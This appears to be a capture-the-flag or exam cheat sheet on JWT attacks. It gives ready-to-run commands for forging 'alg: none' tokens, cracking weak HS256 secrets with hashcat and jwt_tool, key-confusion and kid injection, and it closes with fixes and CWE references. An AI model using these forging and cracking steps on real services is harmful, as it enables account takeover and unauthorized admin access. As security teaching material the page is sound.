# JWT attacks

**Signs**: token `eyJhbGciOi...` with two dots, in a cookie, `Authorization: Bearer`, JSON response,
or page `<code>`. Hints: "the badge you carry" (decode), "picks its own lock, say none" (`alg:none`),
"four digits" (weak secret).

## 1. Decode it (always first)
Payload is base64url — **encoded, not encrypted**.
```bash
python scripts/auth/jwt_tool_lite.py decode <token>
echo '<payload_part>' | tr '_-' '/+' | base64 -d 2>/dev/null; echo
python jwt_tool.py <token>                                             # standard tool
```
Or paste it into **jwt.io** / **CyberChef** ("JWT Decode").
Flag or secrets inside? Done (`leak6`). Note claims: `role`, `admin`, `user`, `partner`, `sub`, `exp`.

## 2. `alg: none` (verifier trusts the header)
```bash
python scripts/auth/jwt_tool_lite.py none <token> --set partner=admin
# → header {"alg":"none","typ":"JWT"}, your claims, empty signature: "xxx.yyy."
curl -s -H "Authorization: Bearer <forged>" $T/partner/admin
```
Variants if rejected: `"None"`, `"NONE"`, `"nOnE"`; keep/drop the trailing dot; original signature kept.

Standard tools: `python jwt_tool.py <token> -X a` prints all the `none` variants (`-I -pc partner -pv admin`
to change a claim first). By hand: base64url-encode `{"alg":"none","typ":"JWT"}` and your payload
(CyberChef "To Base64" with the URL-safe alphabet, then delete the `=`), join with `.` and end with `.`.

## 3. Weak HMAC secret (HS256)
```bash
python scripts/auth/jwt_tool_lite.py crack <token> --digits 4          # 0000-9999
python scripts/auth/jwt_tool_lite.py crack <token> -w wordlists/secrets/jwt-secrets.txt
hashcat -m 16500 token.txt wordlists/secrets/jwt-secrets.txt           # tools/hashcat-john.md
john --format=HMAC-SHA256 token.txt --wordlist=...                     # needs jwt2john format
# then forge
python scripts/auth/jwt_tool_lite.py sign <token> --secret 1234 --set role=admin
```
**Standard tools only** (`token.txt` = the whole token on one line):
```bash
hashcat -m 16500 -a 0 token.txt wordlists/secrets/jwt-secrets.txt      # wordlist
hashcat -m 16500 -a 3 token.txt '?d?d?d?d'                             # "four digits" (mask)
hashcat -m 16500 -a 3 token.txt --increment '?l?l?l?l?l?l'             # short lowercase, 1-6 chars
hashcat -m 16500 token.txt --show                                      # → <token>:<secret>
python jwt_tool.py <token> -C -d wordlists/secrets/jwt-secrets.txt     # jwt_tool can crack too
python jwt_tool.py <token> -S hs256 -p '<secret>' -I -pc role -pv admin   # forge with the secret
```
Or forge in **jwt.io** (edit payload, type the secret in the signature box) / **CyberChef** ("JWT Sign").

## 4. Other classic flaws
| Attack | Idea |
|---|---|
| Signature not checked at all | edit payload, keep old signature |
| RS256→HS256 confusion | sign HS256 with the **public key** as the HMAC secret (`jwt_tool -X k -pk pub.pem`) |
| `kid` injection | `"kid":"../../../../dev/null"` + empty secret; or SQLi in `kid` |
| `jku`/`x5u` header | point to your own JWKS |
| Expired token accepted | old tokens still work → replay |

Full tool: [tools/jwt_tool.md](../tools/jwt_tool.md).

Seen in: `leak6` (flag in payload), `auth7` (`alg:none`, `{"partner":"admin"}` →
`/partner/admin`), `auth8` (token in `token` cookie, 4-digit HS256 secret → `role: admin` →
`/accounts/admin`).

## Why it happens
A JWT is **base64-encoded, not encrypted**: anyone can read the payload. Its security comes only
from the signature, and apps break it by: putting secrets in the payload, accepting `alg: none`,
using a weak/guessable HMAC secret, or letting the token choose the algorithm/key (`kid`, `jku`,
RS256→HS256 confusion).
```python
jwt.decode(tok, options={"verify_signature": False})        # trusts any payload
jwt.decode(tok, SECRET, algorithms=jwt.get_unverified_header(tok)["alg"])   # attacker picks alg (none)
SECRET = "secret123"                                         # crackable with hashcat -m 16500
```

## Fix
- Verify the signature with a **pinned** algorithm: `jwt.decode(tok, KEY, algorithms=["HS256"])`.
- Long random secret (≥256 bits) or asymmetric keys; ignore `kid`/`jku` from the token or allowlist them.
- No sensitive data in the payload; short expiry (`exp`), check `aud`/`iss`.

**Explain it (exam)**: "Improper verification of cryptographic signature (CWE-347): the server
accepts `alg: none`, so a forged unsigned token with `"partner":"admin"` is trusted (or: secret
in the payload, CWE-200; weak HMAC secret cracked, CWE-521). Fix: pin the algorithm, strong secret,
no secrets in claims."
